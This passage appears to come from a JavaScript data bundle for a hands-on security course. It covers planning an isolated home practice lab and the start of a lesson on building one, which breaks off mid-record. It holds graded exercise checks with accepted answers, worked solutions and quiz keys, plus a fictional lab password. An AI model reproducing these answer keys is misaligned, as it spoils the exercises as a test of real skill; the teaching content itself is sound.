`,module:"32-toolkit"},{schema_version:1,id:"02-plan-a-lab",title:"Planning a home lab",summary:"Choose the computer, calculate memory and disk, give every machine its network, and close the door to the internet before anything is built.",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["home lab","virtual machines","isolation","networks","planning"],objectives:["Calculate what a practice lab needs","Choose the right network for the attack machine and the targets","Find an open door from the internet into a lab","Pick an address range that does not collide with others"],standards:{nist:["SP 800-125","SP 800-125B"],cis:["Control 12"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner/lab",apps:["terminal","labplan","casedesk","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Simon Grant",body:"You want a lab at home? Good. Plan it on paper first. I once had a practice target on the internet for a whole weekend, and I was not the only one who practised on it.",icon:"labplan"},toolbox:{plan:{file:"~/lab/plan.txt",spare:0,host:{name:"homelab",mem:32768,own:4096,disk:1e3,used:560,about:"Mini PC with 32 GB of memory. The system itself needs 4096 MB. The disk has 1000 GB, and 560 GB are full of photos, music and backups."},vms:[{id:"attack",name:"attack01",role:"attacker",must:!0,mem:8192,min:2048,disk:80,what:"Linux with your tools. It must reach the targets, and it needs updates."},{id:"web",name:"web-old",role:"target",must:!0,mem:4096,min:1024,disk:20,what:"A website with holes, made for practice."},{id:"dc",name:"dc01",role:"target",must:!0,mem:8192,min:4096,disk:60,what:"A Windows Server that knows all the users of an invented firm."},{id:"client",name:"pc01",role:"target",must:!0,mem:12288,min:4096,disk:64,what:"The Windows computer of an invented employee."},{id:"logs",name:"logs01",role:"helper",mem:16384,min:12288,disk:200,what:"Collects the logs of all machines. Nice to have, for later."}]},decks:[{id:"where",title:"What goes where?",head:"Seven things and their network",intro:"**Lab network** means host-only or internal: machines on this computer see each other, and nobody else sees them. **Home network** means bridged: a neighbour of your television. **NAT** means out to the internet, but nobody comes in.",choices:["Lab network only","NAT","Home network","Nowhere in this house"],cards:[{id:"weak",text:"A practice target with an old web server that has many known holes.",a:"Lab network only",no:"Everybody who can reach it can break in. So nobody but your attack machine may reach it.",why:"It is weak on purpose, so it stays locked in."},{id:"upd",text:"The second network card of the attack machine, for updates.",a:"NAT",no:"It has to fetch updates from the internet, but nobody from outside has to reach it.",why:"Out is possible, in is not. The first card stays in the lab network."},{id:"nas",text:"The box with the backups of the family photos.",a:"Home network",no:"It is not a part of the lab. It stays with the other devices of the house, and the lab must not reach it.",why:"And therefore no practice target may be a neighbour of it."},{id:"sample",text:"A machine in which you want to open an unknown file.",a:"Lab network only",no:"An unknown program would use any way out that it finds. Not even NAT is right, because NAT goes out.",why:"Best of all: a network of its own, with nothing else in it. Lab 12 shows how."},{id:"work",text:"The laptop of your firm, with the data of a client on it.",a:"Home network",no:"It needs the internet for its work and is not a part of the lab. It must not become a neighbour of the targets.",why:"It belongs to the firm. It may use the network of the house, and nothing of the lab may touch it."},{id:"real",text:"A copy of the website of your client, with real customers in the database.",a:"Nowhere in this house",no:"Real data of a client does not belong into a home lab, whatever the network is.",why:"Practise with invented data. Data of clients stays where the contract says."},{id:"share",text:"A practice target that a friend in another town should attack, too.",a:"Lab network only",no:"Do not open a port to the internet for a weak machine. Give your friend a copy of the machine instead, or let both computers join the same VPN.",why:"Send a copy of the machine. Then both of you have one, and neither is open to the world."}]}]},files:[{path:"/home/learner/lab/offers.csv",age:1,content:`name,price,memory_gb,threads,virtualisation,disk
old-laptop,120,8,4,yes,hdd
mini-pc,340,32,16,yes,ssd
used-server,260,64,24,yes,hdd
tablet-pro,390,16,8,no,ssd
workstation,720,64,32,yes,ssd
office-pc,310,16,12,yes,ssd
`},{path:"/home/learner/lab/machines.csv",age:1,content:`name,memory_mb,disk_gb
attack01,4096,80
web-old,1024,20
dc01,4096,60
pc01,4096,64
`},{path:"/home/learner/lab/router.conf",age:30,content:`# Rules of the home router: what comes in from the internet
# outside port -> device, port
forward 51820 -> 192.168.1.10 51820   # VPN to the house
forward 32400 -> 192.168.1.20 32400   # films for the holidays
forward 8080 -> 192.168.1.77 80       # web-old, only for a moment

# devices
device 192.168.1.10 router-vpn
device 192.168.1.20 media-box
device 192.168.1.25 photo-backup
device 192.168.1.77 web-old
`},{path:"/home/learner/lab/networks.txt",age:1,content:`In use already
--------------
home network        192.168.1.0/24
VPN of the firm     10.30.0.0/16
containers          172.17.0.0/16
client Northpier    192.168.40.0/22

Ideas for the lab
-----------------
A  10.30.99.0/24
B  192.168.42.0/24
C  192.168.56.0/24
D  172.17.8.0/24
`}]},checks:[{id:"offer",title:"Read `offers.csv`. You need 16 GB of memory or more, virtualisation, and an SSD, for 400 at most. Two offers fit. Which one has more memory?",type:"answer_submitted",prompt:"Offer",accept:["mini-pc","mini pc"],see:{t:"The computer",id:"s-the-computer"},near:[{k:"ans",v:"office-pc",html:"It fits as well, but it has 16 GB. The other one has twice as much."},{k:"ans",v:"used-server",html:"64 GB sound good, but it has a hard disk. Four machines on one hard disk are no fun."},{k:"ans",v:"workstation",html:"The best one, and far above 400."}],hints:["<code>cat offers.csv</code> shows six offers. Cross out what misses one of the conditions.","Out: too little memory (old-laptop), hard disk (used-server), no virtualisation (tablet-pro), too expensive (workstation). Two are left.","<code>awk -F, &#39;NR&gt;1 &amp;&amp; $3&gt;=16 &amp;&amp; $5==&quot;yes&quot; &amp;&amp; $6==&quot;ssd&quot; &amp;&amp; $2&lt;=400&#39; offers.csv</code> shows both. The one with more memory is <strong>mini-pc</strong>."],learnHtml:"A lab runs several machines at once, so memory comes first. Without <strong>virtualisation</strong> in the processor nothing starts, and a hard disk makes everything slow.",answer:{v:"mini-pc"},titleHtml:"Read <code>offers.csv</code>. You need 16 GB of memory or more, virtualisation, and an SSD, for 400 at most. Two offers fit. Which one has more memory?"},{id:"sum",title:"How much memory do the four machines in `machines.csv` need together, in MB?",type:"answer_submitted",prompt:"MB",accept:["13312","13312 MB","13,312"],see:{t:"The sum",id:"s-the-sum"},near:[{k:"ans",v:"224",html:"That is the disk, in the third column. The memory is in the second."}],hints:["The second column of <code>machines.csv</code> has the numbers.","<code>awk</code> can add up a column: <code>{s+=$2} END{print s}</code>.","<code>awk -F, &#39;NR&gt;1{s+=$2} END{print s}&#39; machines.csv</code> prints <strong>13312</strong>."],learnHtml:"Memory is the limit in nearly every home lab. What counts is the memory of all machines that run at the same time.",answer:{v:"13312"},titleHtml:"How much memory do the four machines in <code>machines.csv</code> need together, in MB?"},{id:"fit",title:"Open the **Lab Planner**. Switch on the four machines that every exercise needs, and make them fit into the memory",detail:"`logs01` can wait. Each machine shows the least that it needs.",type:"simulated_state",condition:"plan.all == ok && plan.mem == ok && plan.min == ok",see:{t:"The sum",id:"s-the-sum"},near:[{k:"if",cond:"plan.all == ok && plan.mem == no",html:"All four are on, but the memory is still not enough. Lower the biggest numbers first."},{k:"if",cond:"plan.all == ok && plan.min == no",html:"One machine has got less than it needs to start. The card tells you which one."},{k:"if",cond:"plan.logs.on == true",html:"<code>logs01</code> alone needs 12 GB. Switch it off for now."}],hints:["Open the Lab Planner. Tick attack01, web-old, dc01 and pc01. The bar for the memory turns red.","Lower the numbers. Under each field stands the least that this system needs.","For example 4096 for attack01, 1024 for web-old, 4096 for dc01 and 4096 for pc01."],learnHtml:"Now put it on paper. In the <strong>Lab Planner</strong>, the machines have generous values that do not fit. A target with nobody working on it needs much less than a computer on a desk.",answer:{steps:["For example 4096 for attack01, 1024 for web-old, 4096 for dc01 and 4096 for pc01."]},titleHtml:"Open the <strong>Lab Planner</strong>. Switch on the four machines that every exercise needs, and make them fit into the memory",detailHtml:"<code>logs01</code> can wait. Each machine shows the least that it needs."},{id:"disk",title:"Snapshots need room, too. Keep 50 % of the disks free for them, and look if the disk is still big enough",type:"simulated_state",condition:"plan.spare >= 50 && plan.disk == ok && plan.all == ok",see:{t:"The sum",id:"s-the-sum"},near:[{k:"if",cond:"plan.spare >= 1 && plan.spare < 50",html:"That is a beginning. Take 50 percent."},{k:"if",cond:"plan.disk == no",html:"Now the disk is too small. Is <code>logs01</code> still switched on?"}],hints:["Above the machines there is a field for the snapshots, in percent.","Write 50 there and press Enter.","224 GB for the machines and 112 GB for snapshots are 336 GB. 440 GB are free, so it fits."],learnHtml:"From the moment of a snapshot, every change goes into an extra file. People who forget that find a full disk in the middle of an exercise.",answer:{steps:["224 GB for the machines and 112 GB for snapshots are 336 GB. 440 GB are free, so it fits."]},titleHtml:"Snapshots need room, too. Keep 50 % of the disks free for them, and look if the disk is still big enough"},{id:"where",title:"**Case Desk**, `What goes where?`: decide for seven things",type:"simulated_state",condition:"deck(where)",see:{t:"Who may talk to whom?",id:"s-who-may-talk-to-whom"},near:[{k:"if",cond:"deck.where == no",html:"Some cards need another look. The reason stands on each of them."}],hints:["Open the <strong>Case Desk</strong>. Weak or unknown things stay in the lab network.","Things of the family and of the firm are no part of the lab. They stay in the home network. NAT is for things that have to go out.","Lab network: the old web server, the unknown file, the target for a friend. NAT: the card for updates. Home network: photo backup and work laptop. Nowhere: real customers."],learnHtml:"Before you give out the networks, decide on seven cases. Ask each time: who has to reach this thing, and who must not?",answer:{steps:["Lab network: the old web server, the unknown file, the target for a friend.","NAT: the card for updates.","Home network: photo backup and work laptop.","Nowhere: real customers."]},titleHtml:"<strong>Case Desk</strong>, <code>What goes where?</code>: decide for seven things"},{id:"targets",title:"Back in the planner: give all three targets a network in which nobody but the lab can reach them",type:"simulated_state",condition:"plan.tout == ok && plan.all == ok",see:{t:"Who may talk to whom?",id:"s-who-may-talk-to-whom"},near:[{k:"if",cond:"plan.web.net == nat || plan.dc.net == nat || plan.client.net == nat",html:"NAT goes out to the internet and even into your home network. A target needs a network without a way out."},{k:"if",cond:"plan.tout == no",html:"At least one target can still go out. Look at the network of all three."}],hints:["Each machine in the Lab Planner has a list called Network.","For a target, choose Host-only or Internal. Take the same one for all three.","Set web-old, dc01 and pc01 to <strong>Host-only</strong>."],learnHtml:"At the moment, all machines are <strong>bridged</strong>: the weak Windows is a neighbour of the family photos, and it can reach the internet.",answer:{steps:["Set web-old, dc01 and pc01 to <strong>Host-only</strong>."]},titleHtml:"Back in the planner: give all three targets a network in which nobody but the lab can reach them"},{id:"attack",title:"Give the attack machine two cards: one to the targets, and one to the internet for updates",type:"simulated_state",condition:"plan.meet == ok && plan.upd == ok && plan.tout == ok",see:{t:"Who may talk to whom?",id:"s-who-may-talk-to-whom"},near:[{k:"if",cond:"plan.meet == no && plan.upd == ok",html:"It has internet, but it does not reach all the targets. Both must be in the same lab network, host-only or internal."},{k:"if",cond:"plan.meet == ok && plan.upd == no",html:"It reaches the targets, but it gets no updates, or it is a member of your home network. Use the second card with NAT."}],hints:["Choose an entry with a plus sign.","It must contain the same network as the targets.","With targets in the host-only network, choose <strong>Host-only + NAT</strong> for attack01."],learnHtml:"The attack machine stands in two worlds: it must reach the targets, and it must fetch updates. Two cards solve that, and the targets still have no way out, because the attack machine does not pass anything on.",answer:{steps:["With targets in the host-only network, choose <strong>Host-only + NAT</strong> for attack01."]},titleHtml:"Give the attack machine two cards: one to the targets, and one to the internet for updates"},{id:"save",title:"Everything is green? Save the plan",type:"simulated_state",condition:"plan.saved == good",see:{t:"Who may talk to whom?",id:"s-who-may-talk-to-whom"},near:[{k:"if",cond:"plan.saved == draft",html:"Saved, but only as a draft. One of the lines is still red."}],hints:["Look at the list &quot;What this plan means&quot;. Is every line green?","If a line is red, it tells you what is missing.","Press <strong>Save the plan</strong> at the bottom."],learnHtml:"A plan in your head is gone in two weeks. The file is also the first page of the notes about your lab.",answer:{steps:["Press <strong>Save the plan</strong> at the bottom."]},titleHtml:"Everything is green? Save the plan"},{id:"door",title:"`router.conf` shows what the router lets in from the internet. Which outside port leads to a practice target?",type:"answer_submitted",prompt:"Port",accept:["8080"],see:{t:"What must never touch the internet",id:"s-what-must-never-touch-the-internet"},near:[{k:"ans",v:"80",html:"That is the port on the machine inside. Which port is open on the outside?"},{k:"ans",v:"32400",html:"That leads to the media box. Not wonderful, but not a practice target."},{k:"ans",v:"51820",html:"That is the VPN, the one door that is made for coming home."}],hints:["<code>cat router.conf</code>. Each line with <code>forward</code> lets something in from the internet.","The device list at the bottom says which address is which machine. <code>web-old</code> is a practice target.","<code>web-old</code> has 192.168.1.77, and the rule for it begins with port <strong>8080</strong>."],learnHtml:"A plan is one thing, the house is another. Port forwarding in a router is the classic hole: set for a moment, forgotten for years.",answer:{v:"8080"},titleHtml:"<code>router.conf</code> shows what the router lets in from the internet. Which outside port leads to a practice target?"},{id:"shut",title:"Close that door: switch the rule off in `router.conf`. The other two must stay",type:"simulated_state",condition:"!has(/home/learner/lab/router.conf, /^\\s*forward\\s+8080/m) && has(/home/learner/lab/router.conf, /^forward 51820/m) && has(/home/learner/lab/router.conf, /^forward 32400/m)",see:{t:"What must never touch the internet",id:"s-what-must-never-touch-the-internet"},near:[{k:"if",cond:"!has(/home/learner/lab/router.conf, /^forward 51820/m)",html:"The VPN is gone, too. Put its line back: <code>forward 51820 -&gt; 192.168.1.10 51820</code>."},{k:"if",cond:"!has(/home/learner/lab/router.conf, /^forward 32400/m)",html:"The media box is gone, too. Put its line back: <code>forward 32400 -&gt; 192.168.1.20 32400</code>."}],hints:["Open the file with <code>nano router.conf</code> and put a <code>#</code> in front of the line with 8080.","With one command: <code>sed -i</code> with a pattern that fits only this line.","<code>sed -i &#39;s/^forward 8080/# forward 8080/&#39; router.conf</code>"],learnHtml:"A comment sign in front of the line switches the rule off, and you still see later what was there. Deleting is also right.",answer:{cmds:["sed -i 's/^forward 8080/# forward 8080/' router.conf"]},titleHtml:"Close that door: switch the rule off in <code>router.conf</code>. The other two must stay"},{id:"range",title:"`networks.txt` has four ideas for the addresses of the lab. Which one collides with nothing?",type:"answer_submitted",prompt:"A, B, C or D",accept:["C","192.168.56.0/24","C 192.168.56.0/24"],see:{t:"Addresses",id:"s-addresses"},near:[{k:"ans",v:"B",html:"192.168.40.0/22 is four times as big as a /24. It covers 192.168.40, 41, 42 and 43."},{k:"ans",v:"A",html:"The VPN of the firm has 10.30.0.0/16. That is everything that begins with 10.30."},{k:"ans",v:"D",html:"The containers have 172.17.0.0/16. That is everything that begins with 172.17."}],hints:["A begins with 10.30, and so does the VPN of the firm. D begins with 172.17, like the containers.","192.168.40.0/22 goes from 192.168.40.0 to 192.168.43.255. Is 192.168.42.0 inside?","Yes, so B is out as well. <strong>C</strong> is free."],learnHtml:"The same address in two places is a trap. Compare each idea with each network that is in use. Remember: <code>/16</code> fixes two numbers, <code>/24</code> fixes three, and <code>/22</code> covers four blocks.",answer:{v:"C"},titleHtml:"<code>networks.txt</code> has four ideas for the addresses of the lab. Which one collides with nothing?"},{id:"days",title:"The trial version of Windows for `pc01` runs for 90 days. You install it today. On which date does it stop?",type:"answer_submitted",prompt:"Date, like 2026-12-31",accept:["2027-02-16","16 February 2027","February 16, 2027","16.02.2027"],see:{t:"Trial versions",id:"s-trial-versions"},near:[{k:"ans",v:"2027-02-18",html:"Three months are not 90 days. Let <code>date</code> count."},{k:"ans",v:"2027-05-17",html:"That is 180 days, the time for Windows Server."}],hints:["<code>date</code> can calculate. The option <code>-d</code> takes a text like <code>+90 days</code>.","<code>+%F</code> prints year, month and day.","<code>date -d &#39;+90 days&#39; +%F</code> prints <strong>2027-02-16</strong>."],learnHtml:"Evaluation versions are the legal way to a Windows for practice. After the last day, the machine shuts down by itself every hour, usually in the middle of something.",answer:{v:"2027-02-16"},titleHtml:"The trial version of Windows for <code>pc01</code> runs for 90 days. You install it today. On which date does it stop?"}],flags:[],quiz:[{id:"q1",prompt:"Why does a practice target need a network without a way out?",options:["Because updates would fill its disk","Because a machine with internet would be too slow to practise on","Because it is weak on purpose, and others would find it"],correct:2,explanation:"Machines with known holes are found within hours or even minutes when they are open to the internet. And a target that somebody has taken over could attack others from your address.",promptHtml:"Why does a practice target need a network without a way out?",optionsHtml:["Because updates would fill its disk","Because a machine with internet would be too slow to practise on","Because it is weak on purpose, and others would find it"],explHtml:"Machines with known holes are found within hours or even minutes when they are open to the internet. And a target that somebody has taken over could attack others from your address."},{id:"q2",prompt:"What is the difference between host-only and bridged?",options:["Host-only is encrypted between the machines, and bridged is not encrypted","Host-only is for one machine, bridged for several","Bridged needs a cable, host-only uses Wi-Fi","Host-only stays inside your computer, bridged joins the home network"],correct:3,explanation:"A bridged machine gets an address from your router and is a neighbour of the television and the backup box.",promptHtml:"What is the difference between host-only and bridged?",optionsHtml:["Host-only is encrypted between the machines, and bridged is not encrypted","Host-only is for one machine, bridged for several","Bridged needs a cable, host-only uses Wi-Fi","Host-only stays inside your computer, bridged joins the home network"],explHtml:"A bridged machine gets an address from your router and is a neighbour of the television and the backup box."},{id:"q3",prompt:"Your computer has 32 GB of memory. The system needs 4 GB. What can you give to running machines?",options:["32 GB, because memory is shared","28 GB at most, and a little less is wiser","16 GB, because half of the memory must always be free"],correct:1,explanation:"Memory of a running machine is taken from the host. When it runs out, everything becomes slow or a machine is stopped.",promptHtml:"Your computer has 32 GB of memory. The system needs 4 GB. What can you give to running machines?",optionsHtml:["32 GB, because memory is shared","28 GB at most, and a little less is wiser","16 GB, because half of the memory must always be free"],explHtml:"Memory of a running machine is taken from the host. When it runs out, everything becomes slow or a machine is stopped."},{id:"q4",prompt:"The lab uses 192.168.42.0/24, and a client uses 192.168.40.0/22. What can happen?",options:["The client can read the disks of your lab","Nothing, since a router keeps them apart","The lab gets faster, because both of them are private networks","Your computer sends packets for the client into your lab"],correct:3,explanation:"192.168.40.0/22 covers 192.168.40.0 to 192.168.43.255. The same addresses exist twice, and the computer chooses one way. At best nothing works. At worst you test the wrong machine.",promptHtml:"The lab uses 192.168.42.0/24, and a client uses 192.168.40.0/22. What can happen?",optionsHtml:["The client can read the disks of your lab","Nothing, since a router keeps them apart","The lab gets faster, because both of them are private networks","Your computer sends packets for the client into your lab"],explHtml:"192.168.40.0/22 covers 192.168.40.0 to 192.168.43.255. The same addresses exist twice, and the computer chooses one way. At best nothing works. At worst you test the wrong machine."},{id:"q5",prompt:"What do snapshots cost?",options:["Disk space, and more of it the longer you keep them","Memory, for as long as the machine exists and is running","Nothing, they are only a note in a list"],correct:0,explanation:"From the moment of the snapshot, every change is written into a new file. Plan 30 to 50 percent more disk.",promptHtml:"What do snapshots cost?",optionsHtml:["Disk space, and more of it the longer you keep them","Memory, for as long as the machine exists and is running","Nothing, they are only a note in a list"],explHtml:"From the moment of the snapshot, every change is written into a new file. Plan 30 to 50 percent more disk."}],groups:[{title:"The computer",checks:["offer","sum"]},{title:"The plan",checks:["fit","disk","where","targets","attack","save"]},{title:"The doors",checks:["door","shut","range","days"]}],walk:`<ol>
<li>Filter the offers with <code>awk</code>, or read the table.</li>
<li>Add up the column with the memory.</li>
<li>Lab Planner: switch on four machines, and lower their memory.</li>
<li>Set the reserve for snapshots to 50.</li>
<li>Case Desk: seven things and their networks.</li>
<li>Give the three targets host-only or internal.</li>
<li>Give the attack machine two cards, the same lab network and NAT.</li>
<li>Save the plan.</li>
<li>Find the forwarding to <code>web-old</code> in <code>router.conf</code>.</li>
<li>Put a <code>#</code> in front of it, or delete the line.</li>
<li>Compare four address ranges with the ones in use.</li>
<li>Let <code>date</code> calculate the last day.</li>
</ol>
`,lessonHtml:`<p>A lab is a place where things may break. That only works if nothing that matters stands next to it. So the plan comes first: which computer, which machines, which network, and what must never touch the internet.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How much memory and disk a lab needs</li>
<li>Which network the attack machine gets, and which one the targets get</li>
<li>How a lab gets onto the internet by accident, and how to find that</li>
<li>How to choose addresses that do not collide with a client</li>
</ul>
<h2 id="s-the-computer">The computer</h2>
<p>You do not need a server. For the exercises of all the tracks, this is a good size:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Enough to begin</th>
<th>Comfortable</th>
<th>Why</th>
</tr>
</thead>
<tbody><tr>
<td>Memory</td>
<td>16 GB</td>
<td>32 GB</td>
<td>every running machine takes its share</td>
</tr>
<tr>
<td>Processor</td>
<td>4 cores with <strong>virtualisation</strong> (VT-x or AMD-V)</td>
<td>8 cores</td>
<td>without it, 64-bit machines do not start</td>
</tr>
<tr>
<td>Disk</td>
<td>256 GB <strong>SSD</strong></td>
<td>1 TB SSD</td>
<td>several machines read at the same time. A hard disk makes that painful</td>
</tr>
<tr>
<td>Graphics</td>
<td>anything</td>
<td>anything</td>
<td>a graphics card only helps with password guessing</td>
</tr>
</tbody></table></div>
<p>An old office computer is often the best offer. Many tablets, and computers with an ARM processor, cannot run the usual Intel images, so look twice.</p>
<p>You can filter a list of offers with <code>awk</code>:</p>
<pre><code class="language-bash">awk -F, &#39;NR&gt;1 &amp;&amp; $3&gt;=16 &amp;&amp; $6==&quot;ssd&quot; {print $1, $2}&#39; offers.csv
</code></pre>
<p><code>-F,</code> sets the comma as the separator, <code>NR&gt;1</code> leaves out the heading, and <code>$3</code> is the third column.</p>
<h2 id="s-the-sum">The sum</h2>
<p>Add up what runs <strong>at the same time</strong>, not what you own:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Machine</th>
<th>Memory that works</th>
<th>Disk</th>
</tr>
</thead>
<tbody><tr>
<td>Linux without a desktop</td>
<td>1 GB</td>
<td>10 to 20 GB</td>
</tr>
<tr>
<td>Attack machine with a desktop</td>
<td>2 to 4 GB</td>
<td>60 to 80 GB</td>
</tr>
<tr>
<td>Windows 11</td>
<td>4 GB</td>
<td>64 GB</td>
</tr>
<tr>
<td>Windows Server</td>
<td>4 GB</td>
<td>60 GB</td>
</tr>
<tr>
<td>Collecting logs with a search engine</td>
<td>12 GB or more</td>
<td>200 GB</td>
</tr>
</tbody></table></div>
<p>Then take away what the computer needs for itself, about 4 GB. And add disk for <strong>snapshots</strong>: from the moment of the snapshot, every change goes into an extra file. 30 to 50 percent is a good reserve.</p>
<h2 id="s-who-may-talk-to-whom">Who may talk to whom?</h2>
<p>You know the kinds of network from module 7. For a lab, they mean this:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Network</th>
<th>Reaches the internet</th>
<th>Reached from your home</th>
<th>Use it for</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Host-only</strong></td>
<td>no, but it can reach this computer itself. So no shared folders, and no open services on that card</td>
<td>only from this computer</td>
<td>targets, and the first card of the attack machine</td>
</tr>
<tr>
<td><strong>Internal</strong></td>
<td>no</td>
<td>no, not even from this computer</td>
<td>targets, unknown files</td>
</tr>
<tr>
<td><strong>NAT</strong></td>
<td>yes</td>
<td>no</td>
<td>updates of the attack machine</td>
</tr>
<tr>
<td><strong>Bridged</strong></td>
<td>yes</td>
<td><strong>yes, by everybody</strong></td>
<td>nearly never in a lab</td>
</tr>
</tbody></table></div>
<p>The usual pattern:</p>
<pre><code> internet
    |  NAT (card 2, only for updates)
 [ attack01 ]
    |  host-only (card 1)
    +-------- web-old
    +-------- dc01
    +-------- pc01
</code></pre>
<p>The targets have <strong>one</strong> card, and it does not lead out. They do not need updates: they are weak on purpose. A machine that must be installed over the internet gets NAT for one hour, and loses it before the first exercise.</p>
<p>NAT is no wall in the other direction. A machine behind NAT can usually reach your home network, because it goes out through your computer. That is a second reason why targets do not get NAT.</p>
<h2 id="s-what-must-never-touch-the-internet">What must never touch the internet</h2>
<ul>
<li><strong>Practice targets.</strong> The whole internet is searched for open ports all day long. A machine with a known hole is found within hours, often within minutes.</li>
<li><strong>A machine with an unknown file in it.</strong></li>
<li><strong>Management pages</strong>: the web page of the hypervisor, of the router, of the storage box.</li>
</ul>
<p>How does it happen anyway? Hardly ever on purpose. It is the <strong>port forwarding</strong> in the home router, set &quot;only for a moment&quot;. It is the bridged card, chosen because it &quot;simply worked&quot;. It is <strong>UPnP</strong>, a function with which programs open ports in the router by themselves. Switch it off.</p>
<p>Look at the rules of your router from time to time, and ask for each line: who needs that today? If a friend should use your lab, send a copy of the machine, or connect both computers with a VPN.</p>
<p>And one rule about data: real data of a client never goes into a home lab. Invent some.</p>
<h2 id="s-addresses">Addresses</h2>
<p>A lab network needs an address range, and it must not overlap with a network that you also want to reach: your home, the VPN of the firm, the containers on your computer, the client. Otherwise the same address exists twice, and your computer picks one. In a bad case you test the wrong machine.</p>
<p><code>/24</code> means that the first three numbers are fixed. <code>/22</code> is four times as big: <code>192.168.40.0/22</code> goes from <code>192.168.40.0</code> to <code>192.168.43.255</code>. <code>/16</code> fixes only the first two numbers. Many hypervisors use <code>192.168.56.0/24</code> for host-only networks.</p>
<h2 id="s-trial-versions">Trial versions</h2>
<p>You do not have to buy Windows for a lab. Microsoft offers evaluation versions: Windows 11 Enterprise runs for 90 days and Windows Server for 180. Write the end date into your notes and take a snapshot right after the installation. The date command calculates it:</p>
<pre><code class="language-bash">date -d &#39;+90 days&#39; +%F
</code></pre>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/125/final" target="_blank" rel="noopener noreferrer">NIST SP 800-125, Guide to Security for Full Virtualization Technologies</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/125/b/final" target="_blank" rel="noopener noreferrer">NIST SP 800-125B, Secure Virtual Network Configuration for Virtual Machine Protection</a></li>
<li><a href="https://www.rfc-editor.org/rfc/rfc1918" target="_blank" rel="noopener noreferrer">RFC 1918, Address Allocation for Private Internets</a></li>
<li><a href="https://www.microsoft.com/en-us/evalcenter/" target="_blank" rel="noopener noreferrer">Microsoft Evaluation Center</a></li>
</ul>
`,module:"32-toolkit"},{schema_version:1,id:"03-build-the-lab",title:"Building the lab",summary:"Clone an attack machine from a golden image, lock the target into its network, prove both, and write a script that resets everything in seconds.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["virtual machines","golden image","linked clone","snapshots","host-only network","automation"],objectives:["Build machines from one golden image","Prove who can reach whom","Take snapshots before every exercise","Reset a whole lab with one script"],standards:{nist:["SP 800-125"],cis:["Control 4"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["vmm","toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner/lab",apps:["terminal","slipway","vmwin","editor","files","guide"],open:["slipway","terminal"],banner:!1,notify:{title:"From Simon Grant",body:"I have put a golden image and an old web server on your computer. Build yourself an attack machine from the image. And look at the network of web-old before you start it, please.",icon:"slipway"},files:[{path:"/home/learner/lab/README.md",age:2,content:`# Lab on kestrel

base-linux   golden image. Never work in it, only clone it.
web-old      practice target, website with holes
web-older    target of last year

User and password in all of them: learner / shellschool
`}],toolbox:{webfile:{"web-old":"/srv/www/index.html"},leases:{"web-old":"192.168.56.110"}},vmm:{hw:{threads:16,mem:32768,own:4096,disk:400},machines:[{name:"base-linux",os:"ubuntu",cpu:1,mem:2048,disk:40,mode:"nat",state:"off",note:"Golden image. Do not start, clone it.",snaps:[{name:"fresh-2026-11-02",note:"Installed, updated, tools of the team",age:16}]},{name:"web-old",os:"ubuntu",cpu:1,mem:1024,disk:20,mode:"bridged",state:"off",note:"Practice target. Weak on purpose.",files:[{path:"/srv/www/index.html",content:`<h1>Harbour Museum</h1>
<p>Practice target. The word of the day is LIGHTSHIP.</p>
`},{path:"/srv/www/guestbook.txt",content:`Nice museum!
`}]},{name:"web-older",os:"ubuntu",cpu:1,mem:1024,disk:30,mode:"intnet",net:"old-net",state:"off",note:"Target of last year",grown:6,snaps:[{name:"clean",note:"Start of the course",age:420},{name:"before-easter",note:"?",age:230},{name:"test-2",note:"?",age:190}]}]}},checks:[{id:"golden",title:"`base-linux` is the golden image. What is the name of its snapshot?",type:"answer_submitted",prompt:"Snapshot",accept:["fresh-2026-11-02"],see:{t:"The golden image",id:"s-the-golden-image"},near:[{k:"ans",v:"base-linux",html:"That is the machine. Which snapshot does it have?"}],hints:["In Slipway: choose base-linux, then the view Snapshots. In the terminal there is a command for it.","<code>slipway snapshot base-linux list</code>","The name is <strong>fresh-2026-11-02</strong>."],learnHtml:"Simon has prepared one machine carefully, and all others come from it. Its snapshot is the exact state that everybody clones.",answer:{v:"fresh-2026-11-02"},titleHtml:"<code>base-linux</code> is the golden image. What is the name of its snapshot?"},{id:"clone",title:"Make a **linked clone** of `base-linux` from this snapshot, called `attack01`",detail:"Slipway: right click on base-linux, Clone. In the terminal: `slipway clonevm`.",type:"simulated_state",condition:"vmLike(attack01, linked, /base-linux/)",see:{t:"The golden image",id:"s-the-golden-image"},near:[{k:"if",cond:"vm(attack01) && !vmLike(attack01, linked, /base-linux/)",html:"That became a full clone. It works too, but it takes much more disk. Delete it with <code>slipway unregistervm attack01 --delete</code>, and add <code>--options=link</code>."},{k:"cmd",re:"startvm base-linux",fl:"",html:"The golden image is not for working. Switch it off, and clone it."}],hints:["The command is <code>slipway clonevm</code>, and it needs <code>--name</code>, <code>--register</code>, <code>--snapshot</code> and <code>--options=link</code>.","In the window: right click on base-linux, Clone. Choose the snapshot, and &quot;Linked clone&quot;.","<code>slipway clonevm base-linux --name=attack01 --register --snapshot=fresh-2026-11-02 --options=link</code>"],learnHtml:"A <strong>linked clone</strong> stores only what is different from its parent. It is made in a second and takes a few hundred kilobytes instead of gigabytes.",answer:{cmds:["slipway clonevm base-linux --name=attack01 --register --snapshot=fresh-2026-11-02 --options=link"]},titleHtml:"Make a <strong>linked clone</strong> of <code>base-linux</code> from this snapshot, called <code>attack01</code>",detailHtml:"Slipway: right click on base-linux, Clone. In the terminal: <code>slipway clonevm</code>."},{id:"size",title:"Give `attack01` 4096 MB of memory and 2 processors",type:"simulated_state",condition:"vmis(attack01, mem, 4096) && vmis(attack01, cpu, 2)",see:{t:"Network cards",id:"s-network-cards"},near:[{k:"if",cond:"vmup(attack01)",html:"It is running. Memory and processors can only be changed while it is off: <code>slipway controlvm 